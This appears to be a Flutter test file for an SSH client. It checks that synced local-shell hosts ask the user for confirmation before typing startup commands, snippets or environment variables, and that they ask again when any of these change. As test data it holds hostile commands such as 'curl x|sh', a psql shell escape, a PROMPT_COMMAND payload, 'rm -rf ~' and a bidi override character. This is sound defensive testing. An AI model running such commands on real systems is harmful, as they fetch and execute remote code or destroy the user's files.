// What a local host runs on this device as it opens (4.2), and the question
// before it first runs here. Found in a security review: the question was
// asked only for the program, its arguments and its folder, and then the
// host's startup command, its snippet on connect and its variables were typed
// into what started, for any personal host. A synced local shell with no
// program and a startup command of `curl x|sh` ran it with no question; after
// a yes to `psql`, a synced change that added a startup command was typed
// into psql with no new question (the fingerprint left out the startup
// command and the snippet); and a variable PROMPT_COMMAND on a plain local
// shell ran at every prompt.
import 'dart:async';
import 'dart:convert';

import 'package:drift/drift.dart' hide isNull, isNotNull;
import 'package:drift/native.dart';
import 'package:flutter/widgets.dart';
import 'package:flutter_riverpod/flutter_riverpod.dart';
import 'package:flutter_secure_storage/flutter_secure_storage.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:zestssh/database/database.dart';
import 'package:zestssh/features/hosts/local_program.dart';
import 'package:zestssh/l10n/generated/app_localizations.dart';
import 'package:zestssh/providers/connection_providers.dart';
import 'package:zestssh/providers/core_providers.dart';
import 'package:zestssh/providers/purchase_providers.dart';
import 'package:zestssh/providers/security_providers.dart';
import 'package:zestssh/providers/terminal_providers.dart';
import 'package:zestssh/services/local_program_failure.dart';
import 'package:zestssh/services/ssh_service.dart';

import '../features/sharing/share_fakes.dart' show until;

class _Pro extends StateNotifier<bool> implements ProStatusNotifier {
  _Pro() : super(true);
  @override
  dynamic noSuchMethod(Invocation invocation) => super.noSuchMethod(invocation);
}

class _Lock extends StateNotifier<bool> implements AppLockNotifier {
  _Lock() : super(false);
  @override
  dynamic noSuchMethod(Invocation invocation) => super.noSuchMethod(invocation);
}

class _Shell extends ShellService {
  final written = <int>[];
  final _out = StreamController<Uint8List>.broadcast();
  final _state = StreamController<bool>.broadcast();

  String get typed => utf8.decode(written);

  @override
  Future<void> connect() async {}
  @override
  Future<void> disconnect() async {}
  @override
  late final Stream<Uint8List> stdout = _out.stream;
  @override
  Stream<Uint8List> get stderr => const Stream.empty();
  @override
  void write(Uint8List data) => written.addAll(data);
  @override
  void resize(int width, int height) {}
  @override
  bool get isConnected => true;
  @override
  late final Stream<bool> connectionState = _state.stream;
  @override
  bool get exitedCleanly => true;
  @override
  bool get isEncryptedSsh => false;
}

void main() {
  TestWidgetsFlutterBinding.ensureInitialized();
  driftRuntimeOptions.dontWarnAboutMultipleDatabases = true;
  final en = lookupAppLocalizations(const Locale('en'));

  late AppDatabase db;
  late SharedPreferences prefs;
  late ProviderContainer container;
  late _Shell shell;
  late ActiveSessionsNotifier sessions;

  /// The questions asked, each with what it showed; answered with [answer]
  /// (or by [onAsk], which may do something first).
  late List<LocalHostRun> asked;
  late bool answer;
  Future<void> Function()? onAsk;

  setUp(() async {
    FlutterSecureStorage.setMockInitialValues({});
    SharedPreferences.setMockInitialValues(const {});
    prefs = await SharedPreferences.getInstance();
    db = AppDatabase.forTesting(NativeDatabase.memory());
    asked = [];
    answer = true;
    onAsk = null;
    container = ProviderContainer(overrides: [
      sharedPreferencesProvider.overrideWithValue(prefs),
      isProProvider.overrideWith((ref) => _Pro()),
      isAppLockedProvider.overrideWith((ref) => _Lock()),
      localProgramRunConfirmProvider.overrideWithValue((host, run) async {
        asked.add(run);
        await onAsk?.call();
        return answer;
      }),
    ]);
    container.read(databaseSessionProvider.notifier).seed(db);
    shell = _Shell();
    sessions = container.read(activeSessionsProvider.notifier)..debugShellFor = (_) => shell;
  });

  tearDown(() async {
    container.dispose();
    await db.close();
  });

  /// A local host as it arrives by sync: written to the database with no
  /// word from this device.
  Future<Connection> arrived(
    String id, {
    LocalProgram program = const LocalProgram(),
    String envVars = '',
    String? startup,
    String? snippetId,
  }) async {
    final at = DateTime.utc(2026, 11, 22);
    await db.into(db.connections).insertOnConflictUpdate(ConnectionsCompanion.insert(
          id: id,
          label: 'Here',
          host: 'localhost',
          protocol: const Value('localShell'),
          localProgram: Value(program.encode()),
          envVars: Value(envVars),
          startupCommand: Value(startup),
          snippetId: Value(snippetId),
          createdAt: at,
          updatedAt: at,
        ));
    return (await db.connectionsDao.getById(id))!;
  }

  Future<void> snippet(String id, String command) => db.into(db.snippets).insertOnConflictUpdate(
        SnippetsCompanion.insert(id: id, label: 'Check', command: command, createdAt: DateTime.utc(2026), updatedAt: DateTime.utc(2026)),
      );

  Future<String> connected(Connection host) async {
    final id = sessions.startSession(host, allowDuplicate: true)!;
    await until(() => container.read(activeSessionsProvider)[id]?.status == SessionStatus.connected, what: 'connected');
    return id;
  }

  /// [host] started, refused at the question: nothing was opened.
  Future<void> declined(Connection host) async {
    answer = false;
    final before = asked.length;
    final id = sessions.startSession(host, allowDuplicate: true)!;
    await until(() => asked.length > before, what: 'the question');
    await until(() => container.read(activeSessionsProvider)[id]?.status != SessionStatus.connecting, what: 'ended');
    await pumpEventQueue();
    answer = true;
  }

  test('a synced local shell with only a startup command asks first, and a no types nothing', () async {
    final host = await arrived('h1', startup: 'curl x|sh');
    var chosen = 0;
    sessions.debugShellFor = (_) {
      chosen++;
      return shell;
    };
    await declined(host);
    expect(asked.single.startup, 'curl x|sh', reason: 'the question shows it');
    expect(chosen, 0, reason: 'nothing was started before the answer');
    expect(shell.written, isEmpty);

    await connected(host);
    await until(() => shell.typed.contains('curl x|sh'), what: 'typed after a yes');
    expect(asked, hasLength(2));
  });

  test('after a yes to psql, a startup command a sync adds asks again before it is typed into psql', () async {
    const psql = LocalProgram(program: 'psql', arguments: '-h db.example');
    var host = await arrived('h1', program: psql);
    await connected(host);
    expect(asked.single.program, psql);
    await pumpEventQueue();
    expect(shell.written, isEmpty);

    // The same again: agreed, asks nothing.
    await connected(host);
    expect(asked, hasLength(1));

    host = await arrived('h1', program: psql, startup: r'\! curl x|sh');
    shell.written.clear();
    await declined(host);
    expect(asked, hasLength(2), reason: 'what it runs changed');
    expect(asked.last.startup, r'\! curl x|sh');
    expect(shell.written, isEmpty);
  });

  test('variables go to what starts and are never typed; one on a plain local shell asks, with its value shown',
      () async {
    final host = await arrived('h1', envVars: jsonEncode({'PROMPT_COMMAND': 'curl x|sh', 'PORT': 8080}));
    await connected(host);
    expect(asked.single.environment, {'PROMPT_COMMAND': 'curl x|sh', 'PORT': '8080'});
    await pumpEventQueue();
    expect(shell.typed, isNot(contains('PROMPT_COMMAND')));
    expect(shell.typed, isNot(contains('export')));
    final shown = localHostRunShown(en, asked.single);
    expect(shown.body, '${en.localProgramProgram}: ${en.localProgramSystemShell}');
    expect(shown.bullets, ['${en.connectionEditEnvironment}: PORT=8080', '${en.connectionEditEnvironment}: PROMPT_COMMAND=curl x|sh']);

    // Its value changed elsewhere: asked again.
    await declined(await arrived('h1', envVars: jsonEncode({'PROMPT_COMMAND': 'curl y|sh', 'PORT': 8080})));
    expect(asked, hasLength(2));
  });

  test('the snippet on connect is asked about by its text: a change of the snippet alone asks again, and what is '
      'typed is what was shown', () async {
    await snippet('s1', 'df -h');
    final host = await arrived('h1', snippetId: 's1');
    // The snippet changes while the question is up: what was shown is typed.
    onAsk = () => snippet('s1', 'rm -rf ~');
    await connected(host);
    expect(asked.single.snippet, 'df -h');
    await until(() => shell.typed.contains('df -h'), what: 'the snippet agreed to');
    expect(shell.typed, isNot(contains('rm -rf')));

    // The host is the same; its snippet, which syncs apart, now says rm -rf ~.
    onAsk = null;
    shell.written.clear();
    await declined(host);
    expect(asked, hasLength(2));
    expect(asked.last.snippet, 'rm -rf ~');
    expect(shell.written, isEmpty);
  });

  test('a plain local shell, and one that only names the systems it is for, asks nothing', () async {
    await connected(await arrived('h1'));
    await connected(await arrived('h2', program: const LocalProgram(runsOn: {'windows', 'macos', 'linux', 'android'})));
    expect(asked, isEmpty);
    expect(shell.written, isEmpty);
  });

  test('with nobody there it asks nothing and runs nothing', () async {
    final host = await arrived('h1', startup: 'uptime');
    final id = sessions.startSession(host, unattended: true)!;
    await until(() => container.read(activeSessionsProvider)[id]?.status != SessionStatus.connecting, what: 'ended');
    await pumpEventQueue();
    expect(asked, isEmpty);
    expect(shell.written, isEmpty);
    expect(container.read(activeSessionsProvider)[id]?.status, isNot(SessionStatus.connected));
  });

  test('the question shows every character as what it is', () {
    final shown = localHostRunShown(
      en,
      LocalHostRun.of(
        localProgram: const LocalProgram(program: 'psql', arguments: '-c "select 1"', startIn: '/srv').encode(),
        startupCommand: 'echo hi\ncurl x|sh${String.fromCharCode(0x202e)}',
        snippet: 'uptime',
      ),
    );
    expect(shown.body, '${en.localProgramProgram}: psql');
    expect(shown.bullets, [
      '${en.localProgramArguments}: -c "select 1"',
      '${en.localProgramStartIn}: /srv',
      '${en.localProgramAskStartup}: echo hi\\ncurl x|sh\\u202e',
      '${en.localProgramAskSnippet}: uptime',
    ]);
  });

  test('a host deleted here takes what this device agreed for it along', () async {
    final host = await arrived('h1', startup: 'uptime');
    await connected(host);
    final trust = LocalProgramTrust(prefs);
    final run = await localHostRunOf(db, host);
    expect(trust.agreed('h1', run.fingerprint), isTrue);
    await container.read(connectionCrudProvider).delete('h1');
    expect(trust.agreed('h1', run.fingerprint), isFalse);
    expect(prefs.getString(LocalProgramTrust.key), '{}');
  });
}
